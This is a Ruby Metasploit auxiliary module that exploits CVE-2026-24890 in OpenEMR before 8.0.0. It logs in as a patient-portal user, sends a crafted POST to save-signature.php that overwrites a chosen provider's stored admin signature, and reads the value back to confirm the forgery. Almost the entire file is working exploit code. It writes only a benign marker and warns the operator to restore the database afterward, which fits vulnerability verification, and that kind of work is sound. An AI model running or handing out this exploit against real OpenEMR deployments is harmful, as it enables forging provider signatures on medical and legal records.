##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Patient Portal Signature Authorization Bypass (Provider Signature Overwrite)',
        'Description' => %q{
          Authorization bypass (CWE-862/639) in portal/sign/lib/save-signature.php in OpenEMR prior
          to 8.0.0. In the patient-portal path the endpoint takes the target user id and signature
          image from the POST body with no check. By setting type=admin-signature and an arbitrary
          provider user id, an authenticated portal patient can create or OVERWRITE that provider's
          stored admin-signature (signature forgery on medical/legal documents). This module logs in
          as a portal patient, writes a benign marker image to a target provider's admin-signature,
          then reads it back via the companion show-signature.php to confirm the forged value is
          stored. DESTRUCTIVE write against the seeded target row - wrap in a DB snapshot/restore
          (an operator seeds a throwaway provider signature and restores it after the run).
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-24890']],
        'DisclosureDate' => '2026-02-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS, CONFIG_CHANGES]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('USERNAME', [true, 'Portal login username (the attacker patient)', '']),
        OptString.new('PASSWORD', [true, 'Portal password', '']),
        OptString.new('EMAIL', [true, 'Portal patient email (sign-in email, if enforced)', '']),
        OptInt.new('TARGETUSER', [true, 'Provider user id whose admin-signature to forge', 1])
      ]
    )
  end

  MARKER = 'AMNDR24890-FORGED-SIG'.freeze

  def merge_cookies(jar, res)
    res.get_cookies.to_s.split(';').each do |kv|
      k, v = kv.strip.split('=', 2)
      jar[k] = v if k && !k.empty? && !v.nil?
    end
    jar
  end

  def jar_str(jar)
    jar.map { |k, v| "#{k}=#{v}" }.join('; ')
  end

  def portal_login
    jar = {}
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'index.php'),
                           'vars_get' => { 'site' => datastore['SITE'] })
    return nil unless res

    merge_cookies(jar, res)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'get_patient_info.php'),
      'cookie' => jar_str(jar),
      'vars_post' => { 'uname' => datastore['USERNAME'], 'pass' => datastore['PASSWORD'],
                       'passaddon' => datastore['EMAIL'], 'languageChoice' => '1' }
    )
    return nil unless res

    if res.headers['Location'].to_s.include?('&w')
      print_error("Portal login failed (#{res.headers['Location'].to_s.split('index.php').last})")
      return nil
    end
    merge_cookies(jar, res)
    print_good('Portal login successful')
    jar_str(jar)
  end

  def sign_post(cookie, path, body)
    send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'sign', 'lib', path),
      'cookie' => cookie,
      'ctype' => 'application/json',
      'data' => JSON.generate(body)
    )
  end

  def run
    cookie = portal_login
    return if cookie.nil?

    # forge: overwrite TARGETUSER's admin-signature with a benign marker image
    w = sign_post(cookie, 'save-signature.php',
                  { 'pid' => 0, 'user' => datastore['TARGETUSER'], 'type' => 'admin-signature',
                    'is_portal' => true, 'signer' => 'Administrator',
                    'output' => Rex::Text.uri_encode(MARKER) })
    unless w
      print_error('No response from save-signature.php')
      return
    end

    wbody = w.body.to_s
    print_status("POST save-signature.php user=#{datastore['TARGETUSER']} type=admin-signature as portal '#{datastore['USERNAME']}' -> HTTP #{w.code}: #{wbody[0, 40]}")
    if wbody.include?('error')
      print_error('Write rejected - not confirmed')
      return
    end

    # read back via the companion endpoint to prove the forged value is stored
    r = sign_post(cookie, 'show-signature.php',
                  { 'pid' => 0, 'user' => datastore['TARGETUSER'], 'type' => 'admin-signature',
                    'is_portal' => true })
    rbody = r ? r.body.to_s : ''
    stored = rbody.include?(MARKER)

    print_status("Read-back show-signature.php user=#{datastore['TARGETUSER']} -> forged marker stored=#{stored}")

    if stored
      print_good("CVE-2026-24890 confirmed - portal patient overwrote provider user #{datastore['TARGETUSER']}'s " \
                 'admin-signature with an attacker-supplied image (no authorization). Signature forgery (CWE-862).')
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'portal save-signature.php provider signature overwrite')
    else
      print_error('Write accepted but read-back did not show the marker - not confirmed')
    end
  end
end
